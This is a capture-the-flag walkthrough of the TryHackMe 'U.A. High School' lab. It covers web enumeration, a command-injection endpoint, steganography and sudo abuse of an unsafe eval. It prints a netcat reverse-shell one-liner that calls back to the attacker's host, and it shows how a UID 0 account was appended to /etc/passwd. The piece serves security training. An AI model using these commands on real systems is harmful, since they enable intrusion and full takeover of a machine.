# TryHackMe – U.A. High School

## Room Information

| Item | Details |
|---|---|
| Platform | TryHackMe |
| Room | U.A. High School |
| Target IP | `10.112.159.151` |
| Operating System | Ubuntu 20.04.6 LTS |
| Difficulty | As listed on TryHackMe |
| Initial Access | Remote Command Execution |
| Privilege Escalation | Sudo Misconfiguration / Unsafe Eval |
| Final Access | Root |

## 1. Reconnaissance

### 1.1 Nmap Port Scanning

The first step was identifying open ports and running services using Nmap.

**Command:**

```bash
nmap -sV -sC 10.112.159.151 -T4
```

**Results:**

| Port | State | Service | Version |
|---|---|---|---|
| 22/tcp | Open | SSH | OpenSSH 8.2p1 Ubuntu |
| 80/tcp | Open | HTTP | Apache httpd 2.4.41 |

**Additional Information:**

- Target IP: `10.112.159.151`
- Host Status: Up
- HTTP Title: `U.A. High School`
- Web Server: Apache/2.4.41 (Ubuntu)
- Closed Ports: 998

**Analysis:**

Two open ports were identified:

- Port 22: SSH remote access.
- Port 80: HTTP web application.

### 1.2 Homepage Inspection

The website was accessed through:

`http://10.112.159.151/`

The homepage displayed the title **U.A. High School – Beta**.

The website contained the following sections:

- About
- Courses
- Admissions
- Contact

## 2. Web Enumeration

### 2.1 Directory Enumeration Using Gobuster

Gobuster was used to discover directories and files.

**Command:**

```bash
gobuster dir --url http://10.112.159.151/ -w /usr/share/wordlists/dirb/common.txt
```

**Results:**

| Path | HTTP Status | Size |
|---|---:|---:|
| `/.htpasswd` | 403 | 279 |
| `/.htaccess` | 403 | 279 |
| `/.hta` | 403 | 279 |
| `/assets` | 301 | 317 |
| `/index.html` | 200 | 1988 |
| `/server-status` | 403 | 279 |

The `/assets/` directory was selected for further investigation.

### 2.2 Contact Page Inspection

The following page was discovered:

`http://10.112.159.151/contact.html`

The HTML source revealed a contact form using the POST method.

The form contained four required fields:

- Name
- Email
- Subject
- Message

The form referenced `action="#"`, indicating that no separate submission endpoint was specified.

### 2.3 Assets Directory Enumeration

A second Gobuster scan was performed against the assets directory.

**Command:**

```bash
gobuster dir --url http://10.112.159.151/assets -w /usr/share/wordlists/dirb/common.txt
```

**Results:**

| Path | HTTP Status | Size |
|---|---:|---:|
| `.hta` | 403 | 279 |
| `.htpasswd` | 403 | 279 |
| `.htaccess` | 403 | 279 |
| `images/` | 301 | 324 |
| `index.php` | 200 | 0 |

The PHP endpoint was selected for further investigation.

### 2.4 GET Parameter Discovery Using FFUF

FFUF was used to identify interesting GET parameters accepted by the PHP endpoint.

**Command:**

```bash
ffuf -u 'http://10.112.159.151/assets/index.php?FUZZ=id' \
-mc all -ic -t 100 \
-w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt \
-fs 0
```

**Result:**

```text
cmd [Status: 200, Size: 72, Words: 1, Lines: 1]
```

The parameter `cmd` was identified for further investigation.

### 2.5 Confirming Remote Command Execution

The following command was executed:

```bash
curl -s 'http://10.112.159.151/assets/index.php?cmd=id' | base64 -d
```

**Output:**

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Analysis:**

The result confirmed that the PHP endpoint executed operating-system commands remotely.

The commands were running under the `www-data` account.

### 2.6 Reverse Shell – Initial Access

A Netcat listener was started on Kali Linux.

```bash
nc -nvlp 4444
```

The following payload was supplied through the vulnerable PHP parameter:

```bash
curl -s 'http://10.112.159.151/assets/index.php' -G \
--data-urlencode 'cmd=rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc 192.168.132.44 4444 >/tmp/f'
```

**Successful connection:**

```text
connect to [192.168.132.44] from (UNKNOWN) [10.112.159.151] 44490
```

The resulting shell prompt was:

```text
www-data@ip-10-112-159-151:/var/www/html/assets$
```

**Result:** Initial access was successfully obtained as `www-data`.

## 3. Local Enumeration

### 3.1 Discovering Hidden Content

The `/var/www` directory was inspected.

```bash
cd /var/www
ls
```

**Output:**

```text
Hidden_Content
html
```

The discovered directory was inspected:

```bash
cd Hidden_Content
ls
cat passphrase.txt
```

**Output:**

```text
QWxsbWlnaHRGb3JldmVyISEhCg==
```

### 3.2 Base64 Decoding

The contents were decoded using:

```bash
echo 'QWxsbWlnaHRGb3JldmVyISEhCg==' | base64 -d
```

**Decoded value:**

```text
AllmightForever!!!
```

This passphrase was retained for further investigation.

### 3.3 Discovering the User Flag

The `deku` home directory was discovered:

```bash
cd /home/deku
ls
```

**Output:**

```text
user.txt
```

An attempt to read the file as `www-data` returned:

```text
cat: user.txt: Permission denied
```

This indicated that additional privileges were required.

## 4. Steganography – Credential Discovery

### 4.1 Discovering Interesting Images

The following directory was enumerated:

```text
/var/www/html/assets/images/
```

Two images were discovered:

```text
oneforall.jpg
yuei.jpg
```

The first image was downloaded to Kali:

```bash
wget http://10.112.159.151/assets/images/oneforall.jpg
```

### 4.2 Header Inspection

An initial Steghide extraction attempt returned:

```text
steghide: the file format of the file "oneforall.jpg" is not supported.
```

The image was inspected with a hexadecimal editor and its file header was corrected.

### 4.3 Extracting Hidden Information

Steghide was used to extract the hidden content:

```bash
steghide extract -sf oneforall.jpg
```

The previously discovered passphrase was supplied.

**Output:**

```text
wrote extracted data to "creds.txt".
```

The extracted file was inspected:

```bash
cat creds.txt
```

The file contained a message addressed to Deku and account credentials.

**Recovered username:**

```text
deku
```

The password is intentionally redacted from this public write-up.

## 5. User Access – SSH Authentication

The recovered credentials were used to authenticate through SSH.

**Command:**

```bash
ssh deku@10.112.159.151
```

Authentication succeeded.

The target identified itself as:

- Ubuntu 20.04.6 LTS
- Linux kernel 5.15.0-138-generic
- x86_64 architecture

The shell prompt confirmed access as:

```text
deku@ip-10-112-159-151:~$
```

### 5.1 Retrieving the User Flag

The user flag was retrieved using:

```bash
cat user.txt
```

**Result:** User flag successfully obtained.

The flag value is omitted from this public write-up.

## 6. Privilege Escalation Enumeration

### 6.1 Checking Sudo Permissions

The following command was executed:

```bash
sudo -l
```

**Relevant output:**

```text
User deku may run the following commands:

(ALL) /opt/NewComponent/feedback.sh
```

This revealed that the `deku` account could execute the feedback script with elevated privileges.

### 6.2 Inspecting the Vulnerable Script

The script was inspected:

```bash
cat /opt/NewComponent/feedback.sh
```

The relevant code was:

```bash
echo "Enter your feedback:"
read feedback

if [[ ... ]]; then
    echo "It is This:"
    eval "echo $feedback"

    echo "$feedback" >> /var/log/feedback.txt
    echo "Feedback successfully saved."
else
    echo "Invalid input. Please provide a valid input."
fi
```

**Vulnerability identified:**

```bash
eval "echo $feedback"
```

The script passes user-controlled input into `eval`, causing the supplied string to be interpreted again by the shell.

Although the script attempts to filter dangerous characters, shell redirection is not adequately prevented.

Because the script runs through sudo, the evaluated operation inherits elevated privileges.

## 7. Root Privilege Escalation

### 7.1 Testing Arbitrary File Write

The script was executed using sudo:

```bash
sudo /opt/NewComponent/feedback.sh
```

The following input was supplied:

```text
ezo > /tmp/ezo.txt
```

The resulting file was inspected:

```bash
cd /tmp
ls
cat ezo.txt
```

**Output:**

```text
ezo
```

This confirmed that shell redirection was being interpreted by the vulnerable `eval` statement.

### 7.2 Creating a UID 0 Account

A password hash was generated using:

```bash
mkpasswd -m md5crypt -s
```

A new account entry was constructed using the generated hash.

**Account entry format:**

```text
xxx:<MD5CRYPT_HASH>:0:0:xxx:/root:/bin/bash
```

The entry was supplied as feedback through the sudo-executed script, with output redirected to `/etc/passwd`:

```text
xxx:<MD5CRYPT_HASH>:0:0:xxx:/root:/bin/bash >> /etc/passwd
```

The resulting entry was verified using:

```bash
tail -n1 /etc/passwd
```

The new account had:

- UID: 0
- GID: 0
- Home directory: `/root`
- Login shell: `/bin/bash`

A UID of 0 provides root-equivalent privileges.

### 7.3 Switching to the New Account

The newly created account was accessed:

```bash
su xxx
```

After supplying the password associated with the generated hash, the session changed to:

```text
root@ip-10-112-159-151:/#
```

**Result:** Root-level access successfully obtained.

### 7.4 Retrieving the Root Flag

The final flag was retrieved using:

```bash
cat /root/root.txt
```

The system displayed the final TryHackMe completion banner and root flag.

**Result:** Root flag successfully obtained.

The flag value is omitted from this public write-up.

## 8. Conclusion

The U.A. High School room demonstrated several important penetration-testing techniques and security weaknesses.

The attack path involved:

1. Network scanning with Nmap.
2. Web directory enumeration using Gobuster.
3. Parameter discovery using FFUF.
4. Exploitation of a remote command execution vulnerability.
5. Establishing a reverse shell using Netcat.
6. Local enumeration and discovery of hidden content.
7. Decoding Base64-encoded information.
8. Extracting credentials through steganography using Steghide.
9. Obtaining SSH access as `deku`.
10. Identifying a sudo misconfiguration involving unsafe use of `eval`.
11. Exploiting shell redirection to append an account with UID 0 to `/etc/passwd`.
12. Obtaining root access and retrieving the root flag.

### Key Lessons Learned

- Never pass untrusted input directly to `eval`.
- Input filtering based on blacklists is unreliable.
- Scripts executed through sudo must be carefully audited.
- File-write permissions on sensitive system files must be strictly controlled.
- Sensitive credentials should never be stored in publicly accessible locations.
- Steganography can conceal important information inside image files.
- Proper enumeration is essential for discovering attack paths.

**Room Status: Completed**

**Initial Access:** www-data

**User Access:** deku

**Final Access:** root
